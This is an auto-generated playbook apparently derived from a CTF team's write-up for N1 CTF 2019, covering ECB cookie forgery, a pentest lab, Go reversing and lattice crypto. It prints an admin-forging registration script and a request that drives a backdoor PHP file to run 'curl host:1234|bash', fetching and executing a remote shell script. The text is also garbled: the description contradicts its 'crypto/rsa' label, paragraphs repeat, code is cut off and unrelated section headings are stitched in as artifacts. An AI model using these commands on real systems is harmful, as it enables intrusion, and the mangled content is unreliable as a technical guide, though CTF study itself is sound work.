# N1 CTF 2019

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-91F9CA7407D92B3B`
> Repository: balsn/ctf_writeup
> Original path: 20190906-n1ctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190906-n1ctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 20190906 N 1 CTF
**Difficulty:** 

## Description

Rogue Mysql server + MySQL LOAD DATA will trigger phar deserialization + ThinkPHP POP chain Writeup in Chinese Writeup in English

## Concept

Rogue Mysql server + MySQL LOAD DATA will trigger phar deserialization + ThinkPHP POP chain Writeup in Chinese Writeup in English

## Objective

Reproduce the documented solution for N1 CTF 2019 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Old Attack(step1)
- Pentest N1ctf2019.lab(step1)
- Pentest N1ctf2019.lab(step1) (command 2)
- Pentest N1ctf2019.lab(step1) (command 3)

## Tools

nmap, curl, python, pwntools, file

## Phases

### exploitation: Old Attack(step1)

This is actually a warm-up crypto challenge. After registering an account, we will be set a cookie auth_name which is base64 encoded. The auth_name will have the following formats: Therefore, it's like a symmetric cipher in ECB mode. We can also infer that each ciphertext block has 16 bytes. This block f50d78b0e3f3833799f7f07d0b97f707 is a 0-byte padding. Our objective is to login as admin. Thus we create a user named p * 16 + admin, and just truncate the first block. The plaintext of the second

```python
#!/usr/bin/env python3
import requests
import re
import secrets
from urllib.parse import unquote
from base64 import b64decode

s = requests.session()
s.get('http://{target_ip}/')
r = s.get('http://{target_ip}/register')
token = <REDACTED_SECRET>'input type="hidden" name="_token" value="(.*)">', r.text)[0]

name = 'p' * 16 + 'admin'

data = {
     '_token': token,
     'name': name,
     'email': secrets.token_urlsafe(32) + '@example.com',
     'password': 'ap0zcj2nfao',
     'password_confirmation': 'ap0zcj2nfao'
}
print('posting')
r = s.post('http://{target_ip}/register', data=data)
assert './userpage/' in r.text
auth = b64decode(unquote(r.cookies.get('auth_name')))
print(auth.hex())
print(len(auth))
```

**Expected:** 24*p:   fb4d379d7d90aa4b963fbf32336bca9d c521178ec906464f23f197b0025ad6fd
16*p:   fb4d379d7d90aa4b963fbf32336bca9d f50d78b0e3f3833799f7f07d0b97f707
16*k:   8309f00ce73438ee8afac0832a3d731a f50d78b0e3f3833799f7f07d0b97f707

### analysis: Pentest N1ctf2019.lab(step1)

This is a penetration testing challenge. We also need privilege escalation to read /root/flag. Let us use nmap to perform a port scan first. The server has FTP(21),SSH(22),HTTP(80) opened. The most suspicous is FTP. We quickly login as anonymous and run ls to list files. The FTP root directory is the same as the web root. There is a backdoor file named mmmmm.php. The parameter enjoy~ will be evaluated. It's trivial to get RCE: We'll probably interact with tty, so run this first: Next, gathering

```php
Welcome to N1ctf2019.lab!
```

**Expected:** # https://evertpot.com/189/
python3 -c "import pty; pty.spawn('/bin/bash')"

### analysis: Pentest N1ctf2019.lab(step1) (command 2)

This is a penetration testing challenge. We also need privilege escalation to read /root/flag. Let us use nmap to perform a port scan first. The server has FTP(21),SSH(22),HTTP(80) opened. The most suspicous is FTP. We quickly login as anonymous and run ls to list files. The FTP root directory is the same as the web root. There is a backdoor file named mmmmm.php. The parameter enjoy~ will be evaluated. It's trivial to get RCE: We'll probably interact with tty, so run this first: Next, gathering

```python
import requests
r= requests.get('http://{target_ip}/mmmmm.php',params={'enjoy~': "system('curl {target_ip}:1234|bash');"})
```

**Expected:** # https://evertpot.com/189/
python3 -c "import pty; pty.spawn('/bin/bash')"

### analysis: Pentest N1ctf2019.lab(step1) (command 3)

This is a penetration testing challenge. We also need privilege escalation to read /root/flag. Let us use nmap to perform a port scan first. The server has FTP(21),SSH(22),HTTP(80) opened. The most suspicous is FTP. We quickly login as anonymous and run ls to list files. The FTP root directory is the same as the web root. There is a backdoor file named mmmmm.php. The parameter enjoy~ will be evaluated. It's trivial to get RCE: We'll probably interact with tty, so run this first: Next, gathering

Documented artifact:
Linux web.n1ctf2019.lab 4.4.0-93-generic #116~14.04.1-Ubuntu SMP Mon Aug 14 16:07:05 UTC 2017 x86_64 x86_64 x86_64 GNU/Linux

NAME="Ubuntu"
VERSION="14.04.5 LTS, Trusty Tahr"
ID=ubuntu
ID_LIKE=debian
PRETTY_NAME="Ubuntu 14.04.5 LTS"
VERSION_ID="14.04"
HOME_URL="http://www.ubuntu.com/"
SUPPORT_URL="http://help.ubuntu.com/"
BUG_REPORT_URL="http://bugs.launchpad.net/ubuntu/"

**Expected:** # https://evertpot.com/189/
python3 -c "import pty; pty.spawn('/bin/bash')"

### analysis: lost in the deep

It should be easy to find out that this challenge is golange reverse challenge. We are given a PE32+ binary and it's stripped. Our first priority is relabeling the function in the binary. I try to use golang_loader_assist.py. But somehow it didn't work. The reason is that there is no segment called .gopclntab. So we should fix this. Once we relabeled the functions, we can find two suspicious functions: main_check and main_dec main_dec decodes your input. It's a base64 decoder with a customized t

```python
def get_gopclntab_seg():
    #   .gopclntab found in PE & ELF binaries, __gopclntab found in macho binaries
    return _get_seg(['.gopclntab', '__gopclntab'])
```

**Expected:** value, weight, unlock options
 [0]  , 0x52 , 0x6 : [1]  [2]  [3]  [4] 
 [1]  , 0x2e , 0x1f: [5]  [6]  [7] 
 [2]  , 0x35 , 0x28:
 [3]  , 0xf  , 0xa : [8]  [9]  [a]  [b]  [c] 
 [4]  , 0x2  , 0x12: [d]  [e] 
 [5]  , 0x33 , 0x16: [f]  [g] 
 [6]  , 0x36 , 0x16:
 [7]  , 0xe  , 0x10: [h]  [i]  [j]  [k] 
 [8]  , 0x1  , 0x24: [l]  [m]  [n] 
 [9]  , 0x2b , 0x11:
 [a]  , 0x56 , 0x6 : [o]  [p]  [q] 
 [b]  , 0x2e , 0x8 : [r]  [s]  [t] 
 [c]  , 0x2f , 0x22:
 [d]  , 0x63 , 0x11:
 [e]  , 0x4b , 0x32:
 [f]  , 0x36 , 0x29: [u] 
 [g]  , 0x6  , 0x2 : [v]  [w]  [x]  [y]  [z] 
 [h]  , 0x1e , 0x22: [A] 
 [i]  , 0x38 , 0x21: [B] 
 [j]  , 0x4f , 0xb :
 [k]  , 0x2c , 0x17: [C] 
 [l]  , 0x1a , 0x2b: [D]  [E]  [F] 
 [m]  , 0x19 , 0x1 : [G]  [H] 
 [n]  , 0x52 , 0x30: [I] 
 [o]  , 0x4  , 0x2 :
 [p]  , 0x10 , 0x3 :
 [q]  , 0x5c , 0xf : [J] 
 [r]  , 0x52 , 0x20: [K]  [L]  [M] 
 [s]  , 0x36 , 0x8 : [N] 
 [t]  , 0x47 , 0x30:
 [u]  , 0x62 , 0x2c:
 [v]  , 0x47 , 0x2 : [O]  [P] 
 [w]  , 0x31 , 0x8 : [Q]  [R]  [S]  [T] 
 [

### analysis: ROPVM

Reverse and find it is XTEA include void decipher(unsigned int num_rounds, uint32_t v[2], uint32_t const key[4]) { unsigned int i; uint32_t v0=v[0], v1=v[1], delta=0x5f3759df, sum=delta*num_rounds; for (i=0; i > 5)) + v0) ^ (sum + key[(sum>>11) & 3]); sum -= delta; v0 -= (((v1 > 5)) + v1) ^ (sum + key[sum & 3]); } v[0]=v0; v[1]=v1; } int main(){ uint64_t v[5] = {0x146d16a886dab2be,0x54f1658f3c9edb52,0x2a33699d19c12643,0xc1ce322600cd9e6b,0}; uint32_t k[4]={0x67343146,0x34313146,0x31314667,0x67343

Documented artifact:
## Misc

### checkin

### N1EGG - A waf, a world

### analysis: ROPVM (command 2)

Reverse and find it is XTEA include void decipher(unsigned int num_rounds, uint32_t v[2], uint32_t const key[4]) { unsigned int i; uint32_t v0=v[0], v1=v[1], delta=0x5f3759df, sum=delta*num_rounds; for (i=0; i > 5)) + v0) ^ (sum + key[(sum>>11) & 3]); sum -= delta; v0 -= (((v1 > 5)) + v1) ^ (sum + key[sum & 3]); } v[0]=v0; v[1]=v1; } int main(){ uint64_t v[5] = {0x146d16a886dab2be,0x54f1658f3c9edb52,0x2a33699d19c12643,0xc1ce322600cd9e6b,0}; uint32_t k[4]={0x67343146,0x34313146,0x31314667,0x67343

Documented artifact:
Final Score: 142

## Crypto

### Baby RSA

Each encrypted number $x$ equal to $(2y+0)^e\ (mod\ N)$ or $(2y+1)^e\ (mod\ N)$, where $y \equiv randint()^2\ (mod\ N)$. Thus, if $2^{-e}x\ (mod\ N)$ is a quadratic residue of $N$, then the original bit is 0; otherwise ,it is 1. Since N is not an odd prime, so the original Euler's criterion $(a|p)\ =\  a^{\frac{p-1}{2}}(mod\ p)$ cannot be used in this problem. The properties of Jacobi symbol, which is the generalization of Legendre symbol, and law of quadratic reciprocity would help to solve this problem.

### analysis: ROPVM (command 3)

Reverse and find it is XTEA include void decipher(unsigned int num_rounds, uint32_t v[2], uint32_t const key[4]) { unsigned int i; uint32_t v0=v[0], v1=v[1], delta=0x5f3759df, sum=delta*num_rounds; for (i=0; i > 5)) + v0) ^ (sum + key[(sum>>11) & 3]); sum -= delta; v0 -= (((v1 > 5)) + v1) ^ (sum + key[sum & 3]); } v[0]=v0; v[1]=v1; } int main(){ uint64_t v[5] = {0x146d16a886dab2be,0x54f1658f3c9edb52,0x2a33699d19c12643,0xc1ce322600cd9e6b,0}; uint32_t k[4]={0x67343146,0x34313146,0x31314667,0x67343

Documented artifact:
### guess_ex
The problem is a modular linear equation where all numbers are mixed with some small error before sending to us:
$$
\<REDACTED_FLAG>
a' &= a + e_a \\
T' &= T + e_T \\
S  &= U + e_S \\
a \in Z_p \quad T &\in Z_p^d \quad U = a \times T \\
\<REDACTED_FLAG>
$$

And we can derive following equation:
$$
\<REDACTED_FLAG>
a' \times T' - S &= (a + e_a) (T + e_T) - (aT + e_S) \\
                  &= a' e_T + T' e_a - (e_a e_T + e_S)\\
\<REDACTED_FLAG>
$$

Now we have a system of linear equations on those error terms. Since those error terms are quite short, we can build a lattice and use LLL to solve the SIS problem:

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20190906-n1ctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190906-n1ctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
